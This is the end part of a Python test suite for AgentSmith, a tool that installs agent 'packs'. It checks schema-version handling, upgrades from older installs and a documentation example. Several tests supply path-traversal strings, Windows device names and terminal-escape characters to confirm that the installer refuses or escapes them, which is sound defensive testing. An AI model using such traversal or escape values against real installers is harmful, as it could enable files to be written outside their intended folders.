                host = host._replace(write_text=write_text, record_state=record_state)
                before = full_tree()
                with self.assertRaises(OSError):
                    packs.apply(host, plan, case.target, ["claude", "codex"], installation, dry_run=False)
                self.assertEqual(full_tree(), before)

    def test_update_arguments_rebuild_each_recorded_pack_from_its_copy(self) -> None:
        import agentsmith
        record = {"name": "data-checks", "version": "0.1.0", "sha256": "sha256:" + "0" * 64, "copied": True,
                  "skills": ["reconcile"], "connectors": [], "profile": False, "verify": []}
        installation = {"agents": ["claude"], "profiles": ["software-dev"], "include_core": True,
                        "assemble_only": False, "safety": {}, "operator": {"name": "n", "role": "r", "bio": "b"},
                        "tracker": {"name": "t", "writes": "ask"}, "capabilities": {}, "packs": [record]}
        arguments = agentsmith.install_arguments_from_manifest({"installation": installation, "scope": "project"},
                                                               Path("shadow"))
        self.assertEqual(arguments[arguments.index("--pack") + 1], "data-checks")
        self.assertTrue(agentsmith.allowed_update_path("target", ".agentsmith/packs/data-checks/x.md", installation))
        self.assertFalse(agentsmith.allowed_update_path("target", ".agentsmith/packs/other/x.md", installation))
        self.assertFalse(agentsmith.allowed_update_path("target", ".agentsmith/packs/data-checks/../../x", installation))

    def test_a_pack_error_escapes_terminal_control_text(self) -> None:
        text = str(packs.PackError("a" + chr(27) + "[2J" + chr(0x9B) + chr(0x202E) + " caf\u00e9\n  next"))
        self.assertEqual(text, "a\\x1b[2J\\x9b\\u202e caf\u00e9\n  next")

    def test_check_relative_refuses_every_escape(self) -> None:
        for bad in ("", "/a", "a/../b", "..", "a//b", "C:x", "a\\b", "\\\\server\\share", "a/./b", "a\x00b",
                    "con", "skills/AUX.md", "nul.txt", "a/com1", "trailing.", "space ", "a/b. /c"):
            with self.subTest(bad=bad):
                with self.assertRaises(packs.PackError):
                    packs.check_relative(bad, "path")
        self.assertEqual(packs.check_relative("skills/a/SKILL.md", "path"), "skills/a/SKILL.md")

    def test_records_validation_refuses_unknown_and_malformed_fields(self) -> None:
        good = {"name": "a", "version": "0.1.0", "sha256": "sha256:" + "0" * 64, "copied": True,
                "skills": ["s"], "connectors": ["c"], "profile": False, "verify": ["v"]}
        packs.validate_records([good])
        for change in ({"extra": 1}, {"name": "../a"}, {"sha256": "abc"}, {"skills": ["../s"]}, {"copied": "yes"}):
            with self.subTest(change=change):
                with self.assertRaises(packs.PackError):
                    packs.validate_records([{**good, **change}])
        with self.assertRaises(packs.PackError):
            packs.validate_file_records({"../x": {"before": None, "after": "0" * 64, "backup": None}})
        with self.assertRaises(packs.PackError):
            packs.validate_file_records({".mcp.json": {"before": None, "after": "0" * 64, "backup": "../evil"}})


class SchemaTests(PackTestCase):
    """The number in agentsmith-pack.toml: 1 is the promised format, 0 the experimental one before it."""

    def numbered(self, value: str, *, more: str = "", folder: str = "numbered") -> Path:
        return self.make_pack(folder, BASE_MANIFEST.replace("schema_version = 1\n", value) + more)

    def test_schema_1_installs_without_advice(self) -> None:
        result = self.install("--pack", str(self.make_pack()))
        self.assert_ok(result)
        self.assertNotIn("schema", result.stdout + result.stderr)

    def test_schema_0_installs_the_same_and_one_line_says_how_to_change_it(self) -> None:
        old = self.numbered("schema_version = 0\n")
        for extra in (("--dry-run",), ()):
            result = self.install("--pack", str(old), *extra)
            self.assert_ok(result)
            said = [line for line in (result.stdout + result.stderr).splitlines() if "schema 0" in line]
            self.assertEqual(len(said), 1, result.stdout + result.stderr)
            self.assertIn("write schema_version = 1 in agentsmith-pack.toml", said[0])
        self.assertIn("pack-data-checks-reconcile ::", (self.target / ".harness/verify.conf").read_text(encoding="utf-8"))
        again = self.install()  # the person who installed the pack cannot change it, so no advice
        self.assert_ok(again)
        self.assertNotIn("schema 0", again.stdout + again.stderr)

    def test_the_advice_is_true(self) -> None:
        """Changing the number alone gives the same pack."""
        def parsed(number: int) -> packs.Pack:
            text = BASE_MANIFEST.replace("schema_version = 1", f"schema_version = {number}")
            files = {"agentsmith-pack.toml": (text.encode(), False), "profile.md": (b"x\n", False),
                     "skills/reconcile/SKILL.md": (SKILL.encode(), False)}
            pack = packs.parse_manifest(files)
            self.assertEqual(pack.schema, number)
            return pack
        old, new = parsed(0), parsed(1)
        for name in ("name", "version", "description", "skills", "profile", "connectors", "verify", "not_proven", "requires"):
            self.assertEqual(getattr(old, name), getattr(new, name))

    def test_a_newer_number_is_refused_before_its_keys_are_read(self) -> None:
        newer = self.numbered("schema_version = 2\n", more="\n[future]\nkey = 1\n")
        for message in ("uses pack schema 2", "reads schema 0 and 1", "Update AgentSmith to a release that reads schema 2"):
            self.assert_refused_without_writes("--pack", str(newer), message=message)
        named = self.numbered("schema_version = 2\n", folder="named",
                              more='\n[requires]\nagentsmith = "7.8.9"\nfuture = true\n')
        self.assert_refused_without_writes("--pack", str(named), message="needs AgentSmith 7.8.9 or later")
        exported = self.run_core("export", "plugin", str(named), "--output", str(self.root / "plugin"))
        self.assertEqual(exported.returncode, 2)
        self.assertIn("needs AgentSmith 7.8.9 or later", exported.stderr)
        self.assertFalse((self.root / "plugin").exists())

    def test_an_installed_pack_can_be_removed_whatever_its_number_is(self) -> None:
        self.assert_ok(self.install("--pack", str(self.make_pack())))
        copy = self.target / ".agentsmith/packs/data-checks"
        manifest = copy / "agentsmith-pack.toml"
        manifest.write_bytes(manifest.read_bytes().replace(b"schema_version = 1", b"schema_version = 2"))
        state = self.state()  # as a later release would have recorded it
        files = packs.snapshot(copy)
        state["installation"]["packs"][0].update(sha256=packs.tree_digest(files), files=packs.file_hashes(files))
        (self.target / ".agentsmith/state.json").write_text(json.dumps(state), encoding="utf-8")
        self.assert_refused_without_writes(message="uses pack schema 2")
        self.assertIn("uses pack schema 2", self.run_core("doctor", "--target", str(self.target)).stdout)
        self.assert_ok(self.install("--without-pack", "data-checks"))
        self.assertFalse(copy.exists())
        self.assertNotIn("pack-data-checks", (self.target / ".harness/verify.conf").read_text(encoding="utf-8"))

    def test_a_value_that_is_no_schema_number_is_refused(self) -> None:
        values = ("", "schema_version = true\n", "schema_version = 1.0\n", 'schema_version = "1"\n',
                  "schema_version = -1\n")
        for index, value in enumerate(values):
            with self.subTest(value=value):
                self.assert_refused_without_writes("--pack", str(self.numbered(value, folder=f"bad-{index}")),
                                                   message="write schema_version = 1")
        huge = self.numbered("schema_version = 0x" + "f" * 6000 + "\n", folder="huge")
        self.assert_refused_without_writes("--pack", str(huge), message="a newer pack schema")
        digits = self.numbered("schema_version = " + "9" * 6000 + "\n", folder="digits")
        self.assert_refused_without_writes("--pack", str(digits), message="is not valid UTF-8 TOML")

    def test_a_manifest_error_names_the_agentsmith_that_the_pack_asks_for(self) -> None:
        """What a later release adds, a key or a value of one, gives a clear answer here."""
        asks = '\n[requires]\nagentsmith = "7.8.9"\n'
        cases = {"top": (BASE_MANIFEST + asks + "\n[future]\nx = 1\n", "has unknown key(s): future"),
                 "pack": (BASE_MANIFEST.replace('license = "MIT"', 'future = "x"') + asks, "[pack] has unknown key(s): future"),
                 "requires": (BASE_MANIFEST + asks + "future = 1\n", "[requires] has unknown key(s): future"),
                 "verify": (BASE_MANIFEST + "future = 1\n" + asks, "[[verify]] has unknown key(s): future"),
                 "connector": (BASE_MANIFEST.replace('command = "npx"', 'command = "npx"\nfuture = 1') + asks,
                               "connector ledger has unknown key(s): future"),
                 "value": (BASE_MANIFEST.replace('profile = "profile.md"', 'profile = "profile.md"\nskills = "all"') + asks,
                           "[pack] skills must be a list of folders"),
                 "transport": (BASE_MANIFEST.replace('command = "npx"\nargs = ["-y", "ledger-mcp@1.2.3"]',
                                                     'url = "https://example.com/mcp"\ntype = "later"') + asks,
                               "connector ledger needs a text url and type http or sse")}
        for name, (manifest, message) in cases.items():
            with self.subTest(name=name):
                self.assert_refused_without_writes(
                    "--pack", str(self.make_pack(f"later-{name}", manifest)),
                    message=message + "; the pack asks for AgentSmith 7.8.9 or later")
        for index, asked in enumerate(("", '\n[requires]\nagentsmith = "0.8.0"\n')):  # an update would not help
            plain = self.make_pack(f"typo-{index}", BASE_MANIFEST.replace("license", "licence") + asked)
            self.assert_refused_without_writes("--pack", str(plain), message="[pack] has unknown key(s): licence\n")
        newer = self.numbered("schema_version = 2\n", folder="met", more='\n[requires]\nagentsmith = "0.8.0"\n')
        self.assert_refused_without_writes("--pack", str(newer), message="Update AgentSmith to a release that reads schema 2")

    def test_the_promised_keys_and_limits_are_not_taken_back(self) -> None:
        """docs/38-pack-format.md promises these for schema 1. Add a key here when it is added there;
        a key that has to go, or a lower limit, needs schema 2."""
        self.assertLessEqual({"schema_version", "pack", "connectors", "verify", "requires"}, packs.TOP_KEYS)
        self.assertLessEqual({"name", "version", "description", "license", "skills", "profile"}, packs.PACK_KEYS)
        self.assertLessEqual({"label", "command", "not_proven"}, packs.VERIFY_KEYS)
        self.assertLessEqual({"agentsmith", "python", "commands"}, packs.REQUIRES_KEYS)
        self.assertLessEqual({"command", "args", "env"}, packs.STDIO_KEYS)
        self.assertLessEqual({"type", "url", "headers"}, packs.REMOTE_KEYS)
        self.assertGreaterEqual((packs.MAX_FILES, packs.MAX_BYTES, packs.MAX_PROFILE_BYTES, packs.MAX_COMMAND),
                                (2000, 20 * 1024 * 1024, 256 * 1024, 2000))
        self.assertIn(1, packs.SCHEMA_VERSIONS)

    def test_a_pack_at_every_promised_limit_is_read(self) -> None:
        name, label = "n" * 64, "l" * 64
        command = "{python} x.py " + "a" * (2000 - 14)
        manifest = (f'schema_version = 1\n[pack]\nname = "{name}"\nversion = "1.2.3-rc.1+b"\n'
                    f'description = "{"d" * 1024}"\nlicense = "MIT"\nskills = ["any/folder/{name}"]\nprofile = "rules/p.md"\n'
                    '[requires]\nagentsmith = "0.10.0"\npython = "3.11"\ncommands = ["git"]\n'
                    f'[connectors.{"C" * 64}]\ntype = "sse"\nurl = "https://example.com/mcp"\nheaders = {{ A = "b" }}\n'
                    f'[[verify]]\nlabel = "{label}"\ncommand = "{command}"\nnot_proven = 125\n'
                    '[[verify]]\nlabel = "b"\ncommand = "python3 y.py"\nnot_proven = 3\n')
        pack = packs.parse_manifest({"agentsmith-pack.toml": (manifest.encode(), False),
                                     f"any/folder/{name}/SKILL.md": (b"x", False),
                                     "rules/p.md": (b"p" * 256 * 1024, False)})
        self.assertEqual((pack.name, pack.skills, pack.not_proven), (name, [(name, f"any/folder/{name}")], {label: 125, "b": 3}))


class OlderInstallTests(PackTestCase):
    """A project in which AgentSmith v0.9.0 installed and locked a schema 0 pack keeps working."""

    def setUp(self) -> None:
        super().setUp()
        recorded = json.loads((ROOT / "tests/fixtures/packs/install-v0.9.0.json").read_text(encoding="utf-8"))
        self.before = {path: text.encode("utf-8") for path, text in recorded["before"].items()}
        self.files = {path: text.encode("utf-8") for path, text in recorded["files"].items()}
        for relative, data in self.files.items():
            path = self.target / relative
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_bytes(data)

    def pack_files(self) -> dict[str, bytes]:
        return {path: data for path, data in tree(self.target).items() if path in self.files and path != ".agentsmith/state.json"}

    def test_the_fixture_is_what_v0_9_0_wrote(self) -> None:
        state = self.state()
        self.assertEqual(state["installation"]["installed_version"], "0.9.0")
        self.assertIn(b"schema_version = 0", self.files[".agentsmith/packs/data-checks/agentsmith-pack.toml"])
        self.assertEqual(json.loads(self.files[".agentsmith/packs.lock.json"])["schema_version"], 0)

    def test_lock_and_doctor_still_read_it(self) -> None:
        self.assert_ok(self.run_core("pack", "lock", "--check", "--target", str(self.target)))
        self.assert_ok(self.run_core("pack", "lock", "--target", str(self.target)))
        doctor = self.run_core("doctor", "--target", str(self.target))
        self.assertNotIn("[pack-", doctor.stdout + doctor.stderr)
        self.assertEqual(self.pack_files(), {path: data for path, data in self.files.items()
                                            if path != ".agentsmith/state.json" and ".bak." not in path})

    @unittest.skipUnless(shutil.which("python3"), "the pack of v0.9.0 names python3")
    def test_its_phase_still_runs(self) -> None:
        result = self.run_core("verify", "--pack", "data-checks", "--target", str(self.target))
        self.assert_ok(result)
        self.assertIn("reconciled", result.stdout)

    def test_a_new_install_keeps_it_and_uninstall_puts_the_files_back(self) -> None:
        records = self.state()["installation"]["packs"]
        before = self.pack_files()
        result = self.install()
        self.assert_ok(result)
        self.assertNotIn("schema 0", result.stdout + result.stderr)
        self.assertEqual(self.pack_files(), before)
        self.assertEqual(self.state()["installation"]["packs"], records)
        self.assert_ok(self.run_core("install", "--uninstall", "--agent", "claude,codex", "--target", str(self.target)))
        for path, data in self.before.items():
            self.assertEqual((self.target / path).read_bytes(), data, path)
        self.assertFalse((self.target / ".agentsmith/packs").exists())
        self.assertFalse((self.target / ".agents/skills/reconcile").exists())
        self.assertNotIn("AGENTSMITH PACK", (self.target / ".harness/verify.conf").read_text(encoding="utf-8"))


class FormatPageTests(PackTestCase):
    """docs/38-pack-format.md: its example works as printed, and it names every key and limit."""

    PAGE = ROOT / "docs" / "38-pack-format.md"

    def example(self) -> Path:
        """Each file of the example: a line with only `path` in bold, then one fenced block."""
        page = self.PAGE.read_text(encoding="utf-8")
        found = dict(re.findall(r"(?ms)^\*\*`([^`\n]+)`\*\*\n\n```[a-z]*\n(.*?)^```$", page))
        self.assertEqual(sorted(found), ["agentsmith-pack.toml", "checks/totals.py", "profile.md", "skills/monthly-report/SKILL.md"])
        folder = self.root / "example"
        for relative, text in found.items():
            path = folder / relative
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(text, encoding="utf-8", newline="")
        return folder

    def test_the_example_installs_and_verifies(self) -> None:
        source = self.example()
        audit = self.run_core("audit", "pack", str(source))
        self.assert_ok(audit)
        self.assertNotIn("pack-schema-old", audit.stdout)
        result = self.run_core("install", "--agent", "claude,codex", "--profile", "software-dev,pack:monthly-report",
                               "--target", str(self.target), "--pack", str(source))
        self.assert_ok(result)
        self.assertNotIn("schema", result.stdout + result.stderr)
        run = lambda *more: self.run_core("verify", "--target", str(self.target), *more)  # noqa: E731
        self.assertEqual(run("--pack", "monthly-report").returncode, 3)  # asked for, and nothing to check
        (self.target / "report").mkdir()
        (self.target / "report" / "total.txt").write_text("30\n", encoding="utf-8")
        (self.target / "report" / "lines.csv").write_text("item,amount\na,10\nb,20\n", encoding="utf-8")
        self.assert_ok(run("--pack", "monthly-report"))
        (self.target / "report" / "lines.csv").write_text("item,amount\na,10\nb,21\n", encoding="utf-8")
        self.assertEqual(run("--pack", "monthly-report").returncode, 1)
        shutil.rmtree(self.target / "report")
        conf = self.target / ".harness" / "verify.conf"
        conf.write_text("\n".join(line for line in conf.read_text(encoding="utf-8").splitlines()
                                  if not line.startswith("unwired ::")) + "\n", encoding="utf-8")
        self.assert_ok(run())  # a full run without such work can finish

    def test_the_example_exports_and_can_be_an_evaluation_arm(self) -> None:
        source = self.example()
        self.assert_ok(self.run_core("export", "plugin", str(source), "--output", str(self.root / "plugin")))
        import evaluate
        self.assertEqual(evaluate.resolve_pack(str(source)).name, "monthly-report")

    def test_the_page_names_every_key_value_and_limit(self) -> None:
        page = self.PAGE.read_text(encoding="utf-8")
        keys = (packs.TOP_KEYS - {"pack", "connectors", "verify", "requires"} | packs.PACK_KEYS | packs.VERIFY_KEYS
                | packs.REQUIRES_KEYS | packs.STDIO_KEYS | packs.REMOTE_KEYS)
        for word in (*sorted(keys), "{python}", "AGENTSMITH_VERIFY_SCOPE", "all", "pack", "only"):
            self.assertIn(f"`{word}`", page)
        for word in ("[pack]", "[requires]", "[connectors.NAME]", "[[verify]]"):
            self.assertIn(word, page)
        for limit in (f"{packs.MAX_FILES:,} files", f"{packs.MAX_BYTES // 1024 ** 2} MiB",
                      f"{packs.MAX_PROFILE_BYTES // 1024} KiB", f"{packs.MAX_COMMAND:,} characters", "1,024 characters"):
            self.assertIn(limit, page)


if __name__ == "__main__":
    unittest.main()
